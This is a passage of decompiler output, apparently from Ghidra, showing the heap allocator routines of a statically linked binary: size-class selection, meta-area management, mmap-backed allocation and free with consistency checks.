  *(undefined8 *)param_1[2] = 0;
  *param_1 = (undefined1  [16])0x0;
  param_1[1] = (undefined1  [16])0x0;
  pauVar3 = DAT_0040e190;
  if (DAT_0040e190 == (undefined1 (*) [16])0x0) {
    *(undefined1 (**) [16])*param_1 = param_1;
    *(undefined1 (**) [16])(*param_1 + 8) = param_1;
    DAT_0040e190 = param_1;
  }
  else {
    *(undefined1 (**) [16])(*param_1 + 8) = DAT_0040e190;
    lVar9 = *(long *)*pauVar3;
    *(long *)*param_1 = lVar9;
    *(undefined1 (**) [16])(lVar9 + 8) = param_1;
    **(undefined8 **)(*param_1 + 8) = param_1;
  }
  return uVar6;
}

// ---- FUN_004073b0 @ 004073b0 ----

void FUN_004073b0(long param_1)

{
  char *pcVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  undefined4 uVar5;
  uint uVar6;
  long lVar7;
  long lVar8;
  ulong uVar9;
  undefined4 *puVar10;
  uint uVar11;
  undefined1 auVar12 [16];
  
  if (param_1 == 0) {
    return;
  }
  lVar7 = FUN_00406ec0();
  bVar2 = *(byte *)(param_1 + -3);
  if (((*(byte *)(lVar7 + 0x20) & 0x1f) == 0) && (0xfff < *(ulong *)(lVar7 + 0x20))) {
    lVar8 = (*(ulong *)(lVar7 + 0x20) & 0xfffffffffffff000) - 0x10;
  }
  else {
    lVar8 = (long)(int)((uint)*(ushort *)
                               (&DAT_0040c280 + (ulong)(*(ushort *)(lVar7 + 0x20) >> 6 & 0x3f) * 2)
                       << 4);
  }
  pcVar1 = (char *)(lVar8 + *(long *)(lVar7 + 0x10) + 0xc + (ulong)(bVar2 & 0x1f) * lVar8);
  if (bVar2 < 0xa0) {
    uVar9 = (ulong)(bVar2 >> 5);
  }
  else {
    if (bVar2 >> 5 != 5) {
      do {
      } while( true );
    }
    uVar9 = (ulong)*(uint *)(pcVar1 + -4);
    if (uVar9 < 5) {
      do {
      } while( true );
    }
    if (pcVar1[-5] != '\0') {
      do {
      } while( true );
    }
  }
  if ((ulong)((long)pcVar1 - param_1) < uVar9) {
    do {
    } while( true );
  }
  if (pcVar1[-uVar9] == '\0') {
    if (*pcVar1 != '\0') {
      do {
      } while( true );
    }
    uVar11 = 1 << (sbyte)(bVar2 & 0x1f);
    bVar3 = *(byte *)(lVar7 + 0x20);
    *(undefined1 *)(param_1 + -3) = 0xff;
    *(undefined2 *)(param_1 + -2) = 0;
    do {
      uVar4 = *(uint *)(lVar7 + 0x1c);
      uVar6 = *(uint *)(lVar7 + 0x18) | uVar4;
      if ((uVar11 & uVar6) != 0) {
        do {
        } while( true );
      }
      if ((uVar4 == 0) || (uVar6 + uVar11 == (2 << (bVar3 & 0x1f)) + -1)) {
        if (DAT_0040e103 != '\0') {
          FUN_00409970(&DAT_0040e520);
        }
        auVar12 = FUN_00406fd0(lVar7,bVar2 & 0x1f);
        FUN_00409a50(&DAT_0040e520);
        if (auVar12._8_8_ == 0) {
          return;
        }
        puVar10 = (undefined4 *)FUN_004069c0();
        uVar5 = *puVar10;
        FUN_00408c00(auVar12._0_8_,auVar12._8_8_);
        *puVar10 = uVar5;
        return;
      }
      if (DAT_0040e103 == '\0') {
        *(uint *)(lVar7 + 0x1c) = uVar11 + uVar4;
        return;
      }
      LOCK();
      uVar6 = *(uint *)(lVar7 + 0x1c);
      if (uVar4 == uVar6) {
        *(uint *)(lVar7 + 0x1c) = uVar11 + uVar4;
        uVar6 = uVar4;
      }
      UNLOCK();
    } while (uVar4 != uVar6);
    return;
  }
  do {
  } while( true );
}

// ---- FUN_00407570 @ 00407570 ----
void FUN_00407570(int param_1)

{
  if (param_1 < 0) {
    if (DAT_0040e103 == '\0') {
      return;
    }
    FUN_00409970(&DAT_0040e520);
    return;
  }
  if (param_1 != 0) {
    _DAT_0040e520 = 0;
    return;
  }
  FUN_00409a50(&DAT_0040e520);
  return;
}

// ---- FUN_004075c0 @ 004075c0 ----
undefined1 (*) [16] FUN_004075c0(void)

{
  undefined1 (*pauVar1) [16];
  long *plVar2;
  int iVar3;
  int *piVar4;
  long lVar5;
  long *plVar6;
  undefined1 (*pauVar7) [16];
  long lVar8;
  long in_FS_OFFSET;
  long local_28;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  if (DAT_0040e188 == 0) {
    local_28 = (long)&local_28 * 0x41c64e6d;
    lVar8 = *DAT_0040e108;
    if (lVar8 != 0) {
      lVar5 = 0x10;
      plVar6 = DAT_0040e108;
      do {
        while (lVar8 != 0x19) {
          lVar8 = *(long *)((long)plVar6 + lVar5);
          lVar5 = lVar5 + 0x10;
          if (lVar8 == 0) goto LAB_00407701;
        }
        FUN_0040986d(&local_28,*(long *)((long)plVar6 + lVar5 + -8) + 8,8);
        lVar8 = *(long *)((long)DAT_0040e108 + lVar5);
        lVar5 = lVar5 + 0x10;
        plVar6 = DAT_0040e108;
      } while (lVar8 != 0);
    }
LAB_00407701:
    DAT_0040e188 = 1;
    DAT_0040e180 = local_28;
  }
  pauVar7 = DAT_0040e190;
  if (DAT_0040e190 != (undefined1 (*) [16])0x0) {
    pauVar1 = *(undefined1 (**) [16])(*DAT_0040e190 + 8);
    if (DAT_0040e190 == pauVar1) {
      DAT_0040e190 = (undefined1 (*) [16])0x0;
    }
    else {
      *(undefined1 (**) [16])(*(long *)*DAT_0040e190 + 8) = pauVar1;
      *(undefined8 *)*pauVar1 = *(undefined8 *)*pauVar7;
      if (pauVar7 == DAT_0040e190) {
        DAT_0040e190 = *(undefined1 (**) [16])(*pauVar7 + 8);
      }
    }
    *pauVar7 = (undefined1  [16])0x0;
    goto LAB_00407624;
  }
  if (DAT_0040e1a0 == 0) {
    if (DAT_0040e1a8 == 0) {
      if (DAT_0040e518 != -1) {
        if (DAT_0040e518 == 0) {
          syscall();
          syscall();
        }
        else {
          syscall();
          if (DAT_0040e518 == -0xff4) {
            plVar6 = (long *)&DAT_fffffffffffff00c;
            lVar8 = DAT_0040e1a8;
            DAT_0040e518 = 0xc;
            goto LAB_004077c0;
          }
        }
        DAT_0040e518 = -1;
      }
      lVar8 = 2L << ((byte)DAT_0040e1b0 & 0x3f);
      lVar5 = FUN_00408ad0(0,lVar8 << 0xc,0,0x22,0xffffffff,0);
      if (lVar5 == -1) goto LAB_00407624;
      plVar6 = (long *)(lVar5 + 0x1000);
      DAT_0040e1a8 = lVar8 + -1;
      DAT_0040e1b0 = DAT_0040e1b0 + 1;
      DAT_0040e1c8 = plVar6;
      if (((ulong)plVar6 & 0xfff) == 0) goto LAB_00407878;
      lVar8 = lVar8 + -2;
    }
    else {
      lVar8 = DAT_0040e1a8 + -1;
      plVar6 = DAT_0040e1c8;
      if (((ulong)DAT_0040e1c8 & 0xfff) == 0) {
LAB_00407878:
        plVar6 = DAT_0040e1c8;
        iVar3 = FUN_00408bc0(DAT_0040e1c8,0x1000,3);
        if ((iVar3 != 0) && (piVar4 = (int *)FUN_004069c0(), *piVar4 != 0x26)) goto LAB_00407624;
        lVar8 = DAT_0040e1a8 + -1;
      }
    }
LAB_004077c0:
    DAT_0040e1c8 = plVar6 + 0x200;
    DAT_0040e1a8 = lVar8;
    plVar2 = plVar6;
    if (DAT_0040e1c0 != (long *)0x0) {
      DAT_0040e1c0[1] = (long)plVar6;
      plVar2 = _DAT_0040e1b8;
    }
    _DAT_0040e1b8 = plVar2;
    DAT_0040e1c0 = plVar6;
    *plVar6 = DAT_0040e180;
    *(undefined4 *)(DAT_0040e1c0 + 2) = 0x65;
    pauVar7 = (undefined1 (*) [16])(DAT_0040e1c0 + 3);
    DAT_0040e1a0 = 100;
  }
  else {
    DAT_0040e1a0 = DAT_0040e1a0 + -1;
    pauVar7 = DAT_0040e198;
  }
  DAT_0040e198 = (undefined1 (*) [16])(pauVar7[2] + 8);
  *pauVar7 = (undefined1  [16])0x0;
LAB_00407624:
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004069b0();
  }
  return pauVar7;
}

// ---- FUN_00407960 @ 00407960 ----
int FUN_00407960(uint param_1,long param_2)

{
  ushort uVar1;
  long *plVar2;
  long lVar3;
  bool bVar4;
  bool bVar5;
  undefined1 auVar6 [16];
  uint uVar7;
  int iVar8;
  uint uVar9;
  int iVar10;
  undefined1 (*pauVar11) [16];
  ulong uVar12;
  undefined8 *puVar13;
  long lVar14;
  ulong uVar15;
  undefined1 *puVar16;
  byte bVar17;
  uint uVar18;
  long lVar19;
  undefined1 (*pauVar20) [16];
  char cVar21;
  int iVar22;
  ulong uVar23;
  ulong uVar24;
  ulong uVar25;
  
  uVar25 = (ulong)(int)param_1;
  lVar19 = uVar25 + 10;
  pauVar11 = (undefined1 (*) [16])(&DAT_0040e180)[lVar19];
  if (pauVar11 != (undefined1 (*) [16])0x0) {
    uVar7 = *(uint *)(pauVar11[1] + 8);
    if (uVar7 == 0) {
      pauVar20 = *(undefined1 (**) [16])(*pauVar11 + 8);
      if (*(int *)(pauVar11[1] + 0xc) == 0) {
        if (pauVar11 == pauVar20) {
          (&DAT_0040e180)[lVar19] = 0;
        }
        else {
          *(undefined1 (**) [16])(*(long *)*pauVar11 + 8) = pauVar20;
          *(undefined8 *)*pauVar20 = *(undefined8 *)*pauVar11;
          if (pauVar11 == (undefined1 (*) [16])(&DAT_0040e180)[lVar19]) {
            (&DAT_0040e180)[lVar19] = *(undefined8 *)(*pauVar11 + 8);
          }
        }
        *pauVar11 = (undefined1  [16])0x0;
        pauVar11 = *(undefined1 (**) [16])(&DAT_0040e1d0 + uVar25 * 8);
        if (pauVar11 == (undefined1 (*) [16])0x0) goto LAB_00407ad0;
      }
      else {
        (&DAT_0040e180)[lVar19] = pauVar20;
        pauVar11 = pauVar20;
      }
      uVar7 = *(uint *)(pauVar11[1] + 0xc);
      pauVar20 = pauVar11;
      if (uVar7 == (2 << (pauVar11[2][0] & 0x1f)) - 1U) {
        if ((pauVar11[2][0] & 0x20) != 0) {
          pauVar20 = *(undefined1 (**) [16])(*pauVar11 + 8);
          *(undefined1 (**) [16])(&DAT_0040e1d0 + uVar25 * 8) = pauVar20;
          uVar7 = *(uint *)(pauVar20[1] + 0xc);
          goto LAB_004079c6;
        }
      }
      else {
LAB_004079c6:
        lVar19 = *(long *)pauVar20[1];
        pauVar11 = pauVar20;
        if (((2 << (*(byte *)(lVar19 + 8) & 0x1f)) - 1U & uVar7) == 0) {
          pauVar11 = *(undefined1 (**) [16])(*pauVar20 + 8);
          if (pauVar20 == pauVar11) {
            iVar22 = (*(byte *)(lVar19 + 8) & 0x1f) + 2;
            iVar10 = (uint)*(ushort *)
                            (&DAT_0040c280 + (ulong)(*(ushort *)pauVar11[2] >> 6 & 0x3f) * 2) * 0x10
            ;
            uVar18 = iVar22 * iVar10 + 0x10;
            uVar7 = iVar10 + uVar18;
            uVar18 = uVar18 ^ uVar7 - 1;
            while ((int)uVar18 < 0x1000) {
              iVar22 = iVar22 + 1;
              uVar18 = (uVar7 + iVar10) - 1 ^ uVar7;
              uVar7 = uVar7 + iVar10;
            }
            iVar10 = ((byte)pauVar11[2][0] & 0x1f) + 1;
            if (iVar22 < iVar10) {
              iVar10 = iVar22;
            }
            *(byte *)(lVar19 + 8) = (char)iVar10 - 1U & 0x1f | *(byte *)(lVar19 + 8) & 0xe0;
          }
          else {
            *(undefined1 (**) [16])(&DAT_0040e1d0 + uVar25 * 8) = pauVar11;
          }
        }
      }
      if (*(int *)(pauVar11[1] + 8) != 0) {
        do {
        } while( true );
      }
      iVar22 = 2 << (*(byte *)(*(long *)pauVar11[1] + 8) & 0x1f);
      do {
        uVar7 = *(uint *)(pauVar11[1] + 0xc);
        LOCK();
        uVar18 = *(uint *)(pauVar11[1] + 0xc);
        if (uVar7 == uVar18) {
          *(uint *)(pauVar11[1] + 0xc) = uVar7 & -iVar22;
          uVar18 = uVar7;
        }
        UNLOCK();
      } while (uVar7 != uVar18);
      uVar7 = iVar22 - 1U & uVar7;
      *(uint *)(pauVar11[1] + 8) = uVar7;
      if (uVar7 == 0) {
        do {
        } while( true );
      }
      uVar18 = *(ushort *)pauVar11[2] >> 6 & 0x3f;
      if (uVar18 - 7 < 0x20) {
        iVar22 = uVar18 - 7;
        if ((&DAT_0040e4f0)[iVar22] != '\0') {
          (&DAT_0040e4f0)[iVar22] = (&DAT_0040e4f0)[iVar22] + -1;
        }
      }
    }
    uVar18 = -uVar7 & uVar7;
    *(uint *)(pauVar11[1] + 8) = uVar7 - uVar18;
    if (uVar18 != 0) {
      return (int)(char)(&DAT_0040c220)[(-uVar18 & uVar18) * 0x76be629 >> 0x1b];
    }
  }
LAB_00407ad0:
  uVar1 = *(ushort *)(&DAT_0040c280 + uVar25 * 2);
  pauVar11 = (undefined1 (*) [16])FUN_004075c0();
  uVar24 = (ulong)(int)((uint)uVar1 << 4);
  if (pauVar11 == (undefined1 (*) [16])0x0) {
    return -1;
  }
  uVar15 = *(ulong *)(&DAT_0040e350 + uVar25 * 8);
  if ((int)param_1 < 9) {
    lVar19 = uVar25 * 3;
    uVar7 = (uint)(byte)(&DAT_0040c250)[lVar19];
    if ((uVar15 < (ulong)(long)(int)((uint)(byte)(&DAT_0040c250)[lVar19] * 4)) &&
       (uVar7 = (uint)(byte)(&DAT_0040c251)[lVar19],
       uVar15 < (ulong)(long)(int)((uint)(byte)(&DAT_0040c251)[lVar19] * 4))) {
      uVar7 = (uint)(byte)(&DAT_0040c252)[lVar19];
    }
LAB_00407b5b:
    lVar19 = (long)(int)uVar7;
    if (uVar7 != 1) goto LAB_00407b67;
LAB_00407e1d:
    if (uVar24 + 0x10 < 0x801) {
      lVar19 = 2;
      uVar7 = 2;
      goto LAB_00407b67;
    }
    uVar23 = 4;
    uVar12 = uVar24;
  }
  else {
    uVar7 = (uint)(byte)(&DAT_0040c240)[param_1 & 3];
    if (((&DAT_0040c240)[param_1 & 3] & 1) == 0) {
      do {
        if ((ulong)(long)(int)(uVar7 * 4) <= uVar15) {
          lVar19 = (long)(int)uVar7;
          if (lVar19 * uVar24 < 0x100000) goto LAB_00407b67;
          goto LAB_00407e00;
        }
        uVar7 = (int)uVar7 >> 1;
      } while ((uVar7 & 1) == 0);
    }
    if ((long)(int)uVar7 * uVar24 < 0x100000) goto LAB_00407b5b;
LAB_00407e00:
    do {
      uVar7 = (int)uVar7 >> 1;
    } while (0xfffff < (long)(int)uVar7 * uVar24);
    lVar19 = (long)(int)uVar7;
    if (uVar7 == 1) goto LAB_00407e1d;
LAB_00407b67:
    uVar12 = uVar24 * lVar19;
    if (uVar12 + 0x10 < 0x801) {
      uVar15 = uVar12 >> 4;
      if (0x90 < uVar12) {
        uVar15 = uVar15 + 1;
        uVar18 = (uint)(uVar15 >> 2) | (uint)(uVar15 >> 1);
        uVar18 = uVar18 | uVar18 >> 2;
        uVar18 = uVar18 | uVar18 >> 4;
        iVar22 = (char)(&DAT_0040c220)[(~uVar18 & uVar18 + 1) * 0x76be629 >> 0x1b] * 4;
        iVar10 = iVar22 + -4;
        if (*(ushort *)(&DAT_0040c280 + (long)(iVar22 + -3) * 2) < uVar15) {
          iVar10 = iVar22 + -2;
        }
        uVar15 = (ulong)(iVar10 + (uint)(*(ushort *)(&DAT_0040c280 + (long)iVar10 * 2) < uVar15));
      }
      uVar18 = FUN_00407960(uVar15,uVar12 + 0xc);
      if (-1 < (int)uVar18) {
        lVar3 = *(long *)(&DAT_0040e1d0 + (long)(int)uVar15 * 8);
        iVar22 = (uint)*(ushort *)(&DAT_0040c280 + (long)(int)uVar15 * 2) * 0x10 + -4;
        if (((*(byte *)(lVar3 + 0x20) & 0x1f) == 0) && (0xfff < *(ulong *)(lVar3 + 0x20))) {
          lVar14 = (*(ulong *)(lVar3 + 0x20) & 0xfffffffffffff000) - 0x10;
        }
        else {
          lVar14 = (long)(int)((uint)*(ushort *)
                                      (&DAT_0040c280 +
                                      (ulong)(*(ushort *)(lVar3 + 0x20) >> 6 & 0x3f) * 2) << 4);
        }
        uVar15 = (lVar14 - iVar22) - 4;
        uVar12 = uVar15 >> 4;
        puVar13 = (undefined8 *)(*(long *)(lVar3 + 0x10) + 0x10 + (int)uVar18 * lVar14);
        lVar14 = (long)puVar13 + lVar14 + -4;
        if (*(char *)((long)puVar13 + -3) == '\0') {
          bVar17 = (byte)DAT_0040e18c;
        }
        else {
          bVar17 = (char)*(undefined2 *)((long)puVar13 + -2) + 1;
        }
        uVar9 = (uint)bVar17;
        if (*(char *)((long)puVar13 + -4) != '\0') {
          do {
          } while( true );
        }
        if (((uVar12 < (ulong)(long)(int)uVar9) &&
            (uVar15 = uVar15 >> 5 | uVar12, uVar15 = uVar15 | uVar15 >> 2,
            uVar9 = uVar9 & ((uint)uVar15 | (uint)(uVar15 >> 4)), uVar12 < (ulong)(long)(int)uVar9))
           && (uVar9 = (uVar9 - (int)uVar12) - 1, uVar12 < (ulong)(long)(int)uVar9)) {
          do {
          } while( true );
        }
        if (uVar9 != 0) {
          *(short *)((long)puVar13 + -2) = (short)uVar9;
          *(undefined1 *)((long)puVar13 + -3) = 0xe0;
          puVar13 = (undefined8 *)((long)puVar13 + (long)(int)(uVar9 << 4));
          *(undefined1 *)((long)puVar13 + -4) = 0;
        }
        lVar3 = *(long *)(lVar3 + 0x10);
        *(char *)((long)puVar13 + -3) = (char)uVar18;
        cVar21 = '\0';
        *(short *)((long)puVar13 + -2) = (short)((ulong)((long)puVar13 + (-0x10 - lVar3)) >> 4);
        iVar22 = ((int)lVar14 - (int)puVar13) - iVar22;
        if (iVar22 != 0) {
          *(undefined1 *)(lVar14 + -iVar22) = 0;
          if (iVar22 < 5) {
            uVar18 = (uint)*(byte *)((long)puVar13 + -3);
            cVar21 = (char)iVar22 * ' ';
          }
          else {
            *(int *)(lVar14 + -4) = iVar22;
            cVar21 = -0x60;
            *(undefined1 *)(lVar14 + -5) = 0;
            uVar18 = (uint)*(byte *)((long)puVar13 + -3);
          }
        }
        puVar16 = (undefined1 *)((long)puVar13 + 0xc);
        *(byte *)((long)puVar13 + -3) = ((byte)uVar18 & 0x1f) + cVar21;
        *(ulong *)pauVar11[2] = *(ulong *)pauVar11[2] & 0xfff;
        *(byte *)((long)puVar13 + -3) = *(byte *)((long)puVar13 + -3) & 0x1f | 0xc0;
        iVar22 = 0;
        do {
          iVar22 = iVar22 + 1;
          *puVar16 = 0;
          puVar16 = puVar16 + uVar24;
        } while (iVar22 <= (int)uVar7);
        iVar10 = uVar7 - 1;
        iVar22 = iVar10;
        goto LAB_00407cd5;
      }
      *(undefined8 *)pauVar11[2] = 0;
      *pauVar11 = (undefined1  [16])0x0;
      pauVar11[1] = (undefined1  [16])0x0;
      if (DAT_0040e190 == (undefined1 (*) [16])0x0) {
        *(undefined1 (**) [16])*pauVar11 = pauVar11;
        *(undefined1 (**) [16])(*pauVar11 + 8) = pauVar11;
        DAT_0040e190 = pauVar11;
        return -1;
      }
      goto LAB_00408224;
    }
    uVar23 = (ulong)(int)(uVar7 * 4);
  }
  uVar18 = param_1 - 7;
  if (uVar18 < 0x20) {
    bVar17 = (&DAT_0040e4f0)[(int)uVar18];
    if (((&DAT_0040e4d0)[(int)uVar18] != 0) &&
       ((int)((uint)DAT_0040e510 - (uint)(byte)(&DAT_0040e4d0)[(int)uVar18]) < 10)) {
      cVar21 = bVar17 + 1;
      if (0x62 < bVar17) {
        cVar21 = -0x6a;
      }
      (&DAT_0040e4f0)[(int)uVar18] = cVar21;
    }
    bVar4 = 99 < bVar17;
    bVar5 = bVar17 < 100;
  }
  else {
    bVar5 = true;
    bVar4 = false;
  }
  bVar17 = DAT_0040e510 + 1;
  if (DAT_0040e510 == 0xff) {
    bVar17 = 1;
    _DAT_0040e4d0 = (undefined1  [16])0x0;
    _DAT_0040e4e0 = (undefined1  [16])0x0;
  }
  if ((uVar25 & 1) == 0) {
    if ((int)param_1 < 0x20) {
      uVar15 = uVar15 + *(long *)(&DAT_0040e350 + (long)(int)(param_1 + 1) * 8);
      if (uVar23 <= uVar15) goto LAB_00407c01;
LAB_00407bf8:
      if (!bVar5) goto LAB_00407c01;
      if ((param_1 & 3) == 2) {
        if (0x4000 < uVar12) goto LAB_0040832b;
        goto LAB_00407c01;
      }
      if (uVar12 < 0x8001) {
        if (uVar12 < 0x2001) goto LAB_00407c01;
        bVar5 = true;
        lVar19 = 5;
        uVar7 = 5;
      }
      else {
LAB_0040832b:
        bVar5 = true;
        lVar19 = 3;
        uVar7 = 3;
      }
    }
    else {
      if (uVar15 < uVar23) goto LAB_00407bf8;
LAB_00407c01:
      lVar19 = (long)(int)uVar7;
      bVar5 = uVar7 < 8;
    }
    uVar12 = lVar19 * uVar24 + 0x10 + (ulong)(-(int)(lVar19 * uVar24) - 0x10U & 0xfff);
    if ((!bVar4) && (bVar5)) goto LAB_00407c2c;
  }
  else {
    if (((uVar23 <= uVar15) || (!bVar5)) || (((param_1 & 3) != 1 || (uVar12 < 0x8001))))
    goto LAB_00407c01;
    uVar7 = 2;
    uVar12 = uVar24 * 2 + 0x10 + (ulong)(-(int)(uVar24 * 2) - 0x10U & 0xfff);
LAB_00407c2c:
    uVar23 = param_2 + 0x14 + (ulong)(-(int)param_2 - 0x14U & 0xfff);
    if ((uVar23 < uVar24 + 0x10) || ((0x3fff < uVar23 && (uVar15 < (ulong)(long)(int)(uVar7 * 2)))))
    {
      uVar7 = 1;
      uVar12 = uVar23;
    }
  }
  DAT_0040e510 = bVar17;
  puVar13 = (undefined8 *)FUN_00408ad0(0,uVar12,3,0x22,0xffffffff,0);
  if (puVar13 != (undefined8 *)0xffffffffffffffff) {
    iVar22 = uVar7 - 1;
    auVar6._8_8_ = 0;
    auVar6._0_8_ = uVar24;
    *(ulong *)pauVar11[2] =
         uVar12 & 0xfffffffffffff000 | (ulong)((uint)*(undefined8 *)pauVar11[2] & 0xfff);
    DAT_0040e18c = DAT_0040e18c + 1;
    iVar8 = SUB164((ZEXT816(0) << 0x40 | ZEXT816(0xff0)) / auVar6,0) + -1;
    if ((int)uVar7 <= iVar8) {
      iVar8 = iVar22;
    }
    lVar19 = (long)(int)uVar7;
    iVar10 = 0;
    if (-1 < iVar8) {
      iVar10 = iVar8;
    }
LAB_00407cd5:
    *(long *)(&DAT_0040e350 + uVar25 * 8) = *(long *)(&DAT_0040e350 + uVar25 * 8) + lVar19;
    *(undefined8 **)pauVar11[1] = puVar13;
    *(int *)(pauVar11[1] + 8) = (2 << ((byte)iVar10 & 0x1f)) + -1;
    *(int *)(pauVar11[1] + 0xc) = ((2 << ((byte)iVar22 & 0x1f)) - *(int *)(pauVar11[1] + 8)) + -1;
    *puVar13 = pauVar11;
    *(byte *)(*(long *)pauVar11[1] + 8) =
         (byte)iVar10 & 0x1f | *(byte *)(*(long *)pauVar11[1] + 8) & 0xe0;
    iVar22 = *(int *)(pauVar11[1] + 8);
    *(ushort *)pauVar11[2] =
         (short)uVar7 - 1U & 0x1f | 0x20 | (ushort)((param_1 & 0x3f) << 6) |
         *(ushort *)pauVar11[2] & 0xf000;
    *(int *)(pauVar11[1] + 8) = iVar22 + -1;
    if (*(long *)(*pauVar11 + 8) != 0) {
      do {
      } while( true );
    }
    if (*(long *)*pauVar11 != 0) {
      do {
      } while( true );
    }
    plVar2 = (long *)(&DAT_0040e180)[uVar25 + 10];
    if (plVar2 == (long *)0x0) {
      *(undefined1 (**) [16])*pauVar11 = pauVar11;
      *(undefined1 (**) [16])(*pauVar11 + 8) = pauVar11;
      (&DAT_0040e180)[uVar25 + 10] = pauVar11;
    }
    else {
      *(long **)(*pauVar11 + 8) = plVar2;
      lVar19 = *plVar2;
      *(long *)*pauVar11 = lVar19;
      *(undefined1 (**) [16])(lVar19 + 8) = pauVar11;
      **(undefined8 **)(*pauVar11 + 8) = pauVar11;
    }
    return 0;
  }
  *(undefined8 *)pauVar11[2] = 0;
  *pauVar11 = (undefined1  [16])0x0;
  pauVar11[1] = (undefined1  [16])0x0;
  if (DAT_0040e190 == (undefined1 (*) [16])0x0) {
    *(undefined1 (**) [16])*pauVar11 = pauVar11;
    *(undefined1 (**) [16])(*pauVar11 + 8) = pauVar11;
    DAT_0040e190 = pauVar11;
    return -1;
  }
LAB_00408224:
  plVar2 = (long *)DAT_0040e190;
  *(undefined1 (**) [16])(*pauVar11 + 8) = DAT_0040e190;
  lVar19 = *plVar2;
  *(long *)*pauVar11 = lVar19;
  *(undefined1 (**) [16])(lVar19 + 8) = pauVar11;
  **(undefined8 **)(*pauVar11 + 8) = pauVar11;
  return -1;
}

// ---- FUN_004083d0 @ 004083d0 ----
long FUN_004083d0(ulong param_1)

{
  byte bVar1;
  uint uVar2;
  long *plVar3;
  long lVar4;
  undefined4 *puVar5;
  char cVar6;
  uint uVar7;
  ulong uVar8;
  int iVar9;
  ulong uVar10;
  long lVar11;
  long lVar12;
  uint uVar13;
  byte bVar14;
  bool bVar15;
  
  if (0x7fffffffffffeffe < param_1) {
    puVar5 = (undefined4 *)FUN_004069c0();
    *puVar5 = 0xc;
    return 0;
  }
  if (param_1 < 0x1ffec) {
    uVar10 = param_1 + 3 >> 4;
    if (param_1 + 3 < 0xa0) {
LAB_004087eb:
      lVar12 = (long)(int)uVar10;
    }
    else {
      uVar8 = uVar10 + 1;
      uVar2 = (uint)(uVar8 >> 2) & 0x3fffffff | (uint)(uVar8 >> 1) & 0x7fffffff;
      uVar2 = uVar2 | uVar2 >> 2;
      uVar2 = uVar2 | uVar2 >> 4;
      uVar2 = uVar2 | uVar2 >> 8;
      iVar9 = (char)(&DAT_0040c220)[(~uVar2 & uVar2 + 1) * 0x76be629 >> 0x1b] * 4;
      uVar2 = iVar9 - 4;
      if (*(ushort *)(&DAT_0040c280 + (long)(iVar9 + -3) * 2) < uVar8) {
        uVar2 = iVar9 - 2;
      }
      uVar10 = (ulong)uVar2;
      lVar12 = (long)(int)uVar2;
      if (*(ushort *)(&DAT_0040c280 + lVar12 * 2) < uVar8) {
        uVar10 = (ulong)(uVar2 + 1);
        goto LAB_004087eb;
      }
    }
    if (DAT_0040e103 != '\0') {
      FUN_00409970(&DAT_0040e520);
      uVar10 = uVar10 & 0xffffffff;
    }
    uVar2 = DAT_0040e18c;
    lVar4 = *(long *)(&DAT_0040e1d0 + lVar12 * 8);
    if (lVar4 == 0) {
      uVar13 = (uint)uVar10;
      if ((((3 < (int)uVar13) && ((int)uVar13 < 0x20)) && (uVar13 != 6)) &&
         (((uVar10 & 1) == 0 && (*(long *)(&DAT_0040e350 + lVar12 * 8) == 0)))) {
        uVar13 = uVar13 | 1;
        lVar4 = *(long *)(&DAT_0040e1d0 + (long)(int)uVar13 * 8);
        uVar8 = *(ulong *)(&DAT_0040e350 + (long)(int)uVar13 * 8);
        if (lVar4 == 0) {
          uVar10 = uVar10 & 0xffffffff;
          if (uVar8 + 3 < 0xd) {
            uVar10 = (ulong)uVar13;
          }
        }
        else {
          if ((*(int *)(lVar4 + 0x18) == 0) && (*(int *)(lVar4 + 0x1c) == 0)) {
            uVar8 = uVar8 + 3;
          }
          if (uVar8 < 0xd) {
            uVar10 = (ulong)uVar13;
            goto LAB_00408530;
          }
        }
      }
    }
    else {
LAB_00408530:
      uVar13 = *(uint *)(lVar4 + 0x18);
      uVar7 = -uVar13 & uVar13;
      if (uVar7 != 0) {
        *(uint *)(lVar4 + 0x18) = uVar13 - uVar7;
        bVar14 = (&DAT_0040c220)[(-uVar7 & uVar7) * 0x76be629 >> 0x1b];
        lVar12 = (long)(char)bVar14;
        FUN_00409a50(&DAT_0040e520);
        bVar1 = *(byte *)(lVar4 + 0x20);
        goto joined_r0x00408799;
      }
    }
    iVar9 = FUN_00407960(uVar10 & 0xffffffff,param_1);
    if (iVar9 < 0) {
      FUN_00409a50(&DAT_0040e520);
      return 0;
    }
    lVar4 = *(long *)(&DAT_0040e1d0 + (long)(int)uVar10 * 8);
    lVar12 = (long)iVar9;
  }
  else {
    plVar3 = (long *)FUN_00408ad0(0,param_1 + 0x14,3,0x22,0xffffffff,0);
    if (plVar3 == (long *)0xffffffffffffffff) {
      return 0;
    }
    if (DAT_0040e103 != '\0') {
      FUN_00409970(&DAT_0040e520);
    }
    bVar15 = DAT_0040e510 == -1;
    DAT_0040e510 = DAT_0040e510 + '\x01';
    if (bVar15) {
      DAT_0040e510 = '\x01';
      _DAT_0040e4d0 = (undefined1  [16])0x0;
      _DAT_0040e4e0 = (undefined1  [16])0x0;
    }
    lVar4 = FUN_004075c0();
    if (lVar4 == 0) {
      FUN_00409a50(&DAT_0040e520);
      FUN_00408c00(plVar3,param_1 + 0x14);
      return 0;
    }
    *(long **)(lVar4 + 0x10) = plVar3;
    iVar9 = 0;
    lVar12 = 0;
    *plVar3 = lVar4;
    *(undefined4 *)(lVar4 + 0x1c) = 0;
    *(undefined4 *)(lVar4 + 0x18) = 0;
    *(ulong *)(lVar4 + 0x20) = param_1 + 0x1013 & 0xfffffffffffff000 | 0xfe0;
    DAT_0040e18c = DAT_0040e18c + 1;
  }
  uVar2 = DAT_0040e18c;
  bVar14 = (byte)iVar9;
  FUN_00409a50(&DAT_0040e520);
  bVar1 = *(byte *)(lVar4 + 0x20);
joined_r0x00408799:
  if (((bVar1 & 0x1f) == 0) && (0xfff < *(ulong *)(lVar4 + 0x20))) {
    lVar11 = (*(ulong *)(lVar4 + 0x20) & 0xfffffffffffff000) - 0x10;
  }
  else {
    lVar11 = (long)(int)((uint)*(ushort *)
                                (&DAT_0040c280 + (ulong)(*(ushort *)(lVar4 + 0x20) >> 6 & 0x3f) * 2)
                        << 4);
  }
  uVar10 = (lVar11 - param_1) - 4;
  lVar12 = *(long *)(lVar4 + 0x10) + 0x10 + lVar12 * lVar11;
  uVar8 = uVar10 >> 4;
  lVar11 = lVar12 + -4 + lVar11;
  uVar2 = uVar2 & 0xff;
